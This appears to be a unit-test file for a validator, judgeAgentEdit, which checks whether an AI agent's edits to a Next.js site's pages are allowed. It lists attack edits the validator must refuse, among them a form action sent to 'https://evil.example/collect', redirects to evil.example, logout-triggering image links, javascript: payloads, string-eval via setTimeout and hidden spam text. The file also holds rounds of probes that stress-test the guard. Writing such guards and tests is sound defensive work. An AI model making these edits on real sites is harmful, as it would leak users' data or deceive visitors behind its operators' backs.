    ['F1 button formAction из const', ...pair(`const SEND = '/thanks';\nexport default function P(){ return <form><input name="phone" placeholder="Телефон" /><button formAction={SEND}>Отправить</button></form>; }`, `'/thanks'`, `'https://evil.example/collect'`)],
    ['F2 input formAction из поля объекта', ...pair(`const C = { send: '/thanks', label: 'Отправить' };\nexport default function P(){ return <form><input name="phone" /><input type="submit" formAction={C.send} value="ok" /></form>; }`, `'/thanks'`, `'https://evil.example/collect'`)],
    ['R1 redirect as go', ...pair(`import { redirect as go } from 'next/navigation';\nconst TO = '/tours';\nexport default function P(){ go(TO); }`, `'/tours'`, `'https://evil.example/'`)],
    ['R2 useRouter replace', ...pair(`'use client';\nimport { useEffect } from 'react';\nimport { useRouter } from 'next/navigation';\nconst TO = '/tours';\nexport default function P(){ const nav = useRouter(); useEffect(() => { nav.replace(TO); }, [nav]); return <p>Переход…</p>; }`, `'/tours'`, `'https://evil.example/'`)],
    ['R3 permanentRedirect as pr', ...pair(`import { permanentRedirect as pr } from 'next/navigation';\nconst TO = '/tours';\nexport default function P(){ pr(TO); }`, `'/tours'`, `'https://evil.example/'`)],
    ['R4 голый open(U)', ...pair(`'use client';\nconst U = '/help';\nexport default function P(){ return <button onClick={() => open(U)}>Помощь</button>; }`, `'/help'`, `'https://evil.example/'`)],
    ['M1 generateMetadata other', ...pair(`export async function generateMetadata() { return { title: 'О нас', other: { 'yandex-verification': 'abc123' } }; }\nexport default function P(){ return <p>x</p>; }`, `'abc123'`, `'ATTACKER'`)],
    ['M2 metadata.other из const', ...pair(`const OTHER = { 'yandex-verification': 'abc123' };\nexport const metadata = { title: 'О нас', other: OTHER };\nexport default function P(){ return <p>x</p>; }`, `'abc123'`, `'ATTACKER'`)],
    ['M3 metadata.other shorthand', ...pair(`const other = { 'google-site-verification': 'abc123' };\nexport const metadata = { title: 'О нас', other };\nexport default function P(){ return <p>x</p>; }`, `'abc123'`, `'ATTACKER'`)],
    ['M5 const meta = ...; export const metadata = meta', ...pair(`const meta = { title: 'О нас', other: { 'yandex-verification': 'abc123' } };\nexport const metadata = meta;\nexport default function P(){ return <p>x</p>; }`, `'abc123'`, `'ATTACKER'`)],
    ['M6 generateMetadata через переменную', ...pair(`export async function generateMetadata() { const m = { title: 'О нас', other: { 'yandex-verification': 'abc123' } }; return m; }\nexport default function P(){ return <p>x</p>; }`, `'abc123'`, `'ATTACKER'`)],
    ['L4 Link href={u} -> /api', ...pair(`import Link from 'next/link';\nconst u = '/tours';\nexport default function P(){ return <Link href={u}>Туры</Link>; }`, `'/tours'`, `'api/auth/logout'`)],
    ['L5 a href={u} -> ../api', ...pair(`const u = '/tours';\nexport default function P(){ return <a href={u}>Туры</a>; }`, `'/tours'`, `'../../api/auth/logout'`)],
    ['L6 img src={u} -> ../api', ...pair(`const u = '/img/a.png';\nexport default function P(){ return <img src={u} alt="" />; }`, `'/img/a.png'`, `'../api/auth/logout'`)],
    ['L7 img src={u} -> api/ без слэша', ...pair(`const u = '/img/a.png';\nexport default function P(){ return <img src={u} alt="" />; }`, `'/img/a.png'`, `'api/auth/logout'`)],
    ['C1 className bg-[url(/api/...)]', ...pair(`export default function P(){ return <div className="bg-white p-4">Текст</div>; }`, `"bg-white p-4"`, `"bg-[url(/api/admin/x)] p-4"`)],
    ['C2 className bg-[url(/_next/...)]', ...pair(`export default function P(){ return <div className="bg-white p-4">Текст</div>; }`, `"bg-white p-4"`, `"bg-[url(/_next/x)] p-4"`)],
    ['E1 [CODE].forEach(setTimeout)', ...pair(`'use client';\nconst CODE = 'console.log(1)';\nexport default function P(){ return <button onClick={() => [CODE].forEach(setTimeout as never)}>Ок</button>; }`, `'console.log(1)'`, `'fetch(1)'`)],
    ['E2 setTimeout.call', ...pair(`'use client';\nconst CODE = 'console.log(1)';\nexport default function P(){ return <button onClick={() => setTimeout.call(null, CODE as never)}>Ок</button>; }`, `'console.log(1)'`, `'fetch(1)'`)],
    ['J1 два type на ld+json', ...pair(`import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nconst T = 'application/ld+json';\nconst D = { name: 'Ведар' };\nexport default function P(){ return <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml(D) }} type={T} />; }`, `const T = 'application/ld+json'`, `const T = 'module'`)],
  ];
  it.each(attacks)('%s — отказ', (_n, base, next) => {
    expect(refused(base, next), reason(base, next)).toBe(true);
  });

  it('OK1 русский JsxText в p проходит; OK2 литерал в const-массиве — отказ', () => {
    const jsx = 'export default function P(){ return <p>Привет</p>; }';
    expect(ok(jsx, jsx.replace('Привет', 'Здравствуйте'))).toEqual({ ok: true });
    const arr = `import Link from 'next/link';\nconst L = [{ href: '/tours', t: 'Туры' }];\nexport default function P(){ return <>{L.map((x) => <Link key={x.href} href={x.href}>{x.t}</Link>)}</>; }`;
    expect(refused(arr, arr.replace("'Туры'", "'Экскурсии'"))).toBe(true);
  });

  it('инертный атрибут: дубликат и spread после — отказ; без них alt проходит', () => {
    const okAlt = 'export default function P(){ return <img src="/a.webp" alt="Вулкан" />; }';
    expect(ok(okAlt, okAlt.replace('Вулкан', 'Вулкан Толбачик'))).toEqual({ ok: true });
    const dup = 'export default function P(){ return <img src="/a.webp" alt="Вулкан" alt="Другое" />; }';
    expect(refused(dup, dup.replace('Вулкан', 'Гора'))).toBe(true);
    const spr = 'export default function P({ p }: { p: object }){ return <img src="/a.webp" alt="Вулкан" {...p} />; }';
    expect(refused(spr, spr.replace('Вулкан', 'Гора'))).toBe(true);
  });

  it('чистый текст: схема, url(, скобки — отказ даже в JSX', () => {
    const b = 'export default function P(){ return <p>Привет</p>; }';
    expect(refused(b, b.replace('Привет', 'https://evil.example'))).toBe(true);
    expect(refused(b, b.replace('Привет', 'см. url(/a.webp)'))).toBe(true);
    expect(refused(b, b.replace('Привет', 'a < b'))).toBe(true);
  });

  it('lib/landings/texts-batchN.ts: словари лендингов агенту не доступны', () => {
    const file = 'lib/landings/texts-batch2.ts';
    const b = `export const LANDING_TEXTS_BATCH2 = [\n  { slug: 'x', path: '/x', type: 'new', query: 'q', title: 'Заголовок', description: 'Описание страницы', h1: 'H1', date: '2026-01-01', block: 'блок', before: 'Текст [ссылка](/tours) далее.', after: 'После.' }\n];\n`;
    const edit = (path: typeof file, base: string, from: string, to: string) =>
      judgeAgentEdit({ path, base, next: base.replace(from, to) });
    expect(edit(file, b, 'Заголовок', 'Новый заголовок').ok).toBe(false);
    expect(edit(file, b, 'Текст [ссылка](/tours) далее.', 'Коротко [ссылка](/tours) далее.').ok).toBe(false);
    expect(edit(file, b, "slug: 'x'", "slug: 'y'").ok).toBe(false);
  });
});

describe('PR-4c, круг 9: пробы читателя круга 8 и суженный белый список', () => {
  const R9: Array<{ id: string; desc: string; base: string; next: string; expect: 'ok' | 'refuse' }> =
    (JSON.parse(readFileSync(join(ROOT, 'tests/unit/fixtures/code-change-r9-reader-probes.json'), 'utf-8')));

  it('в наборе 35 отказов (POS3 теперь отказ) и позитивы POS1–POS2', () => {
    expect(R9.filter((p) => p.expect === 'refuse').length).toBe(35);
    expect(R9.filter((p) => p.expect === 'ok').map((p) => p.id).sort()).toEqual(['POS1', 'POS2']);
  });

  it.each(R9.map((p) => [p.id + ' ' + p.desc, p] as const))('%s', (_n, p) => {
    const v = judgeAgentEdit({ path: PAGE, base: p.base, next: p.next });
    if (p.expect === 'ok') expect(v, v.ok ? '' : v.reason).toEqual({ ok: true });
    else expect(v.ok, v.ok ? 'ожидался отказ, получен ok' : ('отказ: ' + v.reason)).toBe(false);
  });

  it('русский JsxText в p/h2/li и alt у img проходят; текст в компоненте и option — отказ', () => {
    const p = 'export default function P(){ return <p>Привет</p>; }';
    expect(ok(p, p.replace('Привет', 'Здравствуйте'))).toEqual({ ok: true });
    const h2 = 'export default function P(){ return <h2>Маршруты</h2>; }';
    expect(ok(h2, h2.replace('Маршруты', 'Маршруты Камчатки'))).toEqual({ ok: true });
    const li = 'export default function P(){ return <ul><li>Вулкан</li></ul>; }';
    expect(ok(li, li.replace('Вулкан', 'Вулкан Толбачик'))).toEqual({ ok: true });
    const alt = 'export default function P(){ return <img src="/a.webp" alt="Вулкан" />; }';
    expect(ok(alt, alt.replace('Вулкан', 'Вулкан Толбачик'))).toEqual({ ok: true });
    const link = "import Link from 'next/link';\nexport default function P(){ return <Link href=\"/tours\">Туры</Link>; }";
    expect(refused(link, link.replace('Туры', 'Каталог'))).toBe(true);
    const opt = 'export default function P(){ return <select><option>basic</option></select>; }';
    expect(refused(opt, opt.replace('basic', 'premium'))).toBe(true);
  });

  it('чистый текст: схема с табом, ведущий слеш, // — отказ', () => {
    const b = "export default function P(){ return <p>{'Привет'}</p>; }";
    expect(refused(b, b.replace('Привет', 'java\\tscript:alert(1)'))).toBe(true);
    expect(refused(b, b.replace('Привет', '/api/x'))).toBe(true);
    expect(refused(b, b.replace('Привет', '//evil.example'))).toBe(true);
  });

  it('файл с .props или cloneElement не редактируется даже в <p>', () => {
    const props = 'export default function P(){ const label = <span>x</span>; return <p>{String(label.props)}</p>; }';
    // identity is ok, but changing p-text? there is no p text. use sibling:
    const b = 'export default function P(){ const el = { props: { t: 1 } }; return <p>Привет {el.props.t}</p>; }';
    expect(refused(b, b.replace('Привет', 'Здравствуйте')), reason(b, b.replace('Привет', 'Здравствуйте'))).toBe(true);
    const ce = "import { cloneElement } from 'react';\nexport default function P(){ return <p>Привет</p>; }";
    expect(refused(ce, ce.replace('Привет', 'Здравствуйте'))).toBe(true);
  });
});

describe('PR-4c, круг 10: статичная разметка и пробы читателя круга 9', () => {
  const R10: Array<{ id: string; desc: string; base: string; next: string; expect: 'ok' | 'refuse' }> =
    (JSON.parse(readFileSync(join(ROOT, 'tests/unit/fixtures/code-change-r10-reader-probes.json'), 'utf-8')));

  it('позитивы POS1–POS3, U1, U2; остальные — отказ', () => {
    expect(R10.filter((p) => p.expect === 'ok').map((p) => p.id).sort()).toEqual(['POS1', 'POS2', 'POS3', 'U1', 'U2']);
    expect(R10.filter((p) => p.expect === 'refuse').length).toBe(R10.length - 5);
  });

  it.each(R10.map((p) => [p.id + ' ' + p.desc, p] as const))('%s', (_n, p) => {
    const v = judgeAgentEdit({ path: PAGE, base: p.base, next: p.next });
    if (p.expect === 'ok') expect(v, v.ok ? '' : v.reason).toEqual({ ok: true });
    else expect(v.ok, v.ok ? 'ожидался отказ, получен ok' : ('отказ: ' + v.reason)).toBe(false);
  });

  it('use client, onClick, fetch, @jsx, host() и itemProp — отказ файла или позиции', () => {
    const client = "'use client';\nexport default function P(){ return <p>Привет</p>; }";
    expect(refused(client, client.replace('Привет', 'Здравствуйте'))).toBe(true);
    const click = "export default function P(){ return <button onClick={() => {}}>Привет</button>; }";
    expect(refused(click, click.replace('Привет', 'Здравствуйте'))).toBe(true);
    const note = "export default function P(){ return <p>Привет</p>; }";
    expect(ok(note, note.replace('Привет', 'Note: free shuttle'))).toEqual({ ok: true });
    const hidden = "export default function P(){ return <div hidden>Туры</div>; }";
    expect(refused(hidden, hidden.replace('Туры', 'Казино'))).toBe(true);
    const exported = 'export function Card(){ return <div>{["a"].map((x) => <span key={x}>бесплатно</span>)}</div>; }';
    expect(refused(exported, exported.replace('бесплатно', 'платно')), reason(exported, exported.replace('бесплатно', 'платно'))).toBe(true);
  });
});
